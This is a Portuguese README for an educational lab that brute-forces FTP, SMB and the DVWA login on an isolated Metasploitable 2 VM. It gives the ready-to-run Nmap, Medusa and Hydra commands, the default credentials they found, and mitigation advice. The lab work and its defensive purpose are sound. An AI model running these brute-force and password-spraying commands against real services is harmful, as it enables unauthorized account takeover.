# dio-medusa-brutoforce-lab

# Simulação de Ataque de Força Bruta com Medusa e Hydra (Kali Linux x Metasploitable 2)

Projeto de laboratório para o desafio da DIO sobre ataques de força bruta e *password spraying* em serviços vulneráveis (FTP, SMB e aplicação web DVWA), com validação de acesso e recomendações de mitigação.

---

## 1. Resumo

O laboratório testa três serviços do Metasploitable 2 (FTP, SMB e DVWA) em um ambiente isolado. Em cada um, o fluxo foi descobrir o serviço, atacar e validar o acesso obtido. Todas as evidências estão em `imagens/` e `evidencias/`.

## 2. Objetivos

* Compreender ataques de força bruta em FTP, Web e SMB.
* Usar Kali Linux, Medusa, Hydra e Nmap em um ambiente controlado.
* Documentar o processo técnico, incluindo erros e correções.
* Identificar vulnerabilidades comuns e propor mitigações.

## 3. Ambiente

| Item | Valor |
| :--- | :--- |
| **Atacante** | Kali Linux em Oracle VirtualBox |
| **Alvo** | Metasploitable 2 (`192.168.56.101`) |
| **Rede** | Host-Only `192.168.56.0/24` |
| **Ferramentas** | Nmap 7.99, Medusa 2.3, Hydra 9.7 |
| **Escopo** | Ambiente isolado, com finalidade educacional |

> **Aviso:** Todos os testes foram feitos em máquinas virtuais próprias e isoladas. Não aplique essas técnicas em sistemas sem autorização por escrito.

## 4. Estrutura do repositório

```text
dio-medusa-brutoforce-lab/
├── README.md
├── imagens/
│   ├── 01-nmap.png
│   ├── 02-ftp-medusa.png
│   ├── 03-ftp-acesso.png
│   ├── 04-dvwa-hydra.png
│   ├── 05-dvwa-logado.png
│   └── 06-smb-spraying.png
├── evidencias/
│   ├── 01-ftp.txt
│   ├── 02-smb.txt
│   └── 03-dvwa.txt
└── wordlists/
    ├── usuarios.txt
    ├── usuarios_smb.txt
    └── senhas.txt
```

## 5. Metodologia

O trabalho seguiu três etapas, repetidas em cada serviço:

1. **Reconhecimento:** identificar portas e versões dos serviços.
2. **Ataque:** testar combinações de usuário e senha com *wordlists* simples.
3. **Validação:** confirmar manualmente o acesso obtido.

## 6. Reconhecimento

```bash
nmap -sV -p 21,22,80,139,445 192.168.56.101
```

**Resultado resumido:**
* **21/tcp:** vsftpd 2.3.4
* **22/tcp:** OpenSSH 4.7p1
* **80/tcp:** Apache 2.2.8
* **139 e 445/tcp:** Samba smbd 3.X a 4.X

![Reconhecimento com Nmap](imagens/01-nmap.png)

## 7. Ataque ao FTP

```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4 -f -v 6
```

**Resultado:**
```text
ACCOUNT FOUND: [ftp] ... User: msfadmin Password: msfadmin [SUCCESS]
```

![Ataque FTP com Medusa](imagens/02-ftp-medusa.png)

**Validação:** login com `msfadmin` e acesso ao diretório `/home/msfadmin`. Em uma primeira tentativa de listagem houve `421 Timeout`, resolvido com o modo passivo (`passive`).

![Acesso FTP validado](imagens/03-ftp-acesso.png)

## 8. Password spraying em SMB

```bash
medusa -h 192.168.56.101 -U wordlists/usuarios_smb.txt -P wordlists/senhas.txt -M smbnt -t 2 -f -v 6
```

**Resultado:**
```text
ACCOUNT FOUND: [smbnt] ... User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

![Password spraying SMB](imagens/06-smb-spraying.png)

O acesso ao compartilhamento administrativo `ADMIN$` mostra que a conta tinha privilégios elevados.

## 9. Ataque ao formulário web (DVWA)

### 9.1 Tentativa com Medusa (descartada)

A primeira tentativa com o módulo `http` do Medusa 2.3 retornou `WARNING: Invalid method: POST` e marcou quatro senhas como válidas em menos de um segundo. Isso é impossível para um teste real, então foi um falso positivo. O resultado foi descartado e a falha documentada.

### 9.2 Ataque com Hydra (válido)

```bash
hydra -L wordlists/usuarios.txt -P wordlists/senhas.txt 192.168.56.101 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" -t 4 -f -V
```

**Resultado:**
```text
[80][http-post-form] host: 192.168.56.101 login: admin password: password
```

![Ataque DVWA com Hydra](imagens/04-dvwa-hydra.png)

**Validação:** login manual com `admin` / `password` no navegador, com acesso ao painel.

![Painel DVWA logado](imagens/05-dvwa-logado.png)

## 10. Credenciais obtidas

| Serviço | Porta | Usuário | Senha | Nível de acesso |
| :--- | :---: | :--- | :--- | :--- |
| **FTP** | 21 | `msfadmin` | `msfadmin` | Leitura em `/home/msfadmin` |
| **SMB** | 445 | `msfadmin` | `msfadmin` | Administrativo (`ADMIN$`) |
| **DVWA** | 80 | `admin` | `password` | Painel web completo |

O padrão encontrado é o uso de senhas padrão da distribuição, iguais ao nome de usuário em dois serviços.

## 11. Problemas encontrados e soluções

1. **Falso positivo do Medusa no HTTP:** o módulo não aplicou o método `POST`. **Solução:** refazer o ataque com Hydra (`http-post-form`) e manter o registro da falha.
2. **Timeout no FTP (421):** o modo ativo foi bloqueado pelo NAT do VirtualBox. **Solução:** usar o modo passivo.
3. **Nomes trocados nas capturas:** a mesma tela foi salva com nomes diferentes. **Solução:** identificar cada imagem pelo conteúdo antes de renomear.

## 12. Recomendações de mitigação

* Trocar senhas padrão de todos os serviços antes de colocá-los em uso.
* Bloquear tentativas repetidas com `fail2ban`, limite de tentativas ou bloqueio temporário.
* Usar autenticação multifator (MFA) em painéis administrativos e acessos remotos.
* Desativar serviços desnecessários (FTP em texto puro, SMB exposto e versões antigas).
* Preferir SFTP ou FTPS em vez de FTP sem criptografia.
* Restringir o SMB a redes internas confiáveis e desativar o acesso anônimo.
* Monitorar logs de autenticação e gerar alertas para padrões de tentativas.
* Aplicar atualizações e rever versões antigas, como `vsftpd 2.3.4` e `Apache 2.2.8`.

## 13. Conclusão

O laboratório mostrou que serviços com credenciais padrão são fáceis de comprometer, mesmo com ferramentas simples. Também mostrou a importância de validar cada resultado: o falso positivo do Medusa só foi identificado porque o acesso foi conferido manualmente.

## 14. Referências

* [Kali Linux](https://kali.org)
* [DVWA (Damn Vulnerable Web Application)](https://github.com)
* [Medusa](http://foofus.net)
* [Nmap](https://nmap.org)
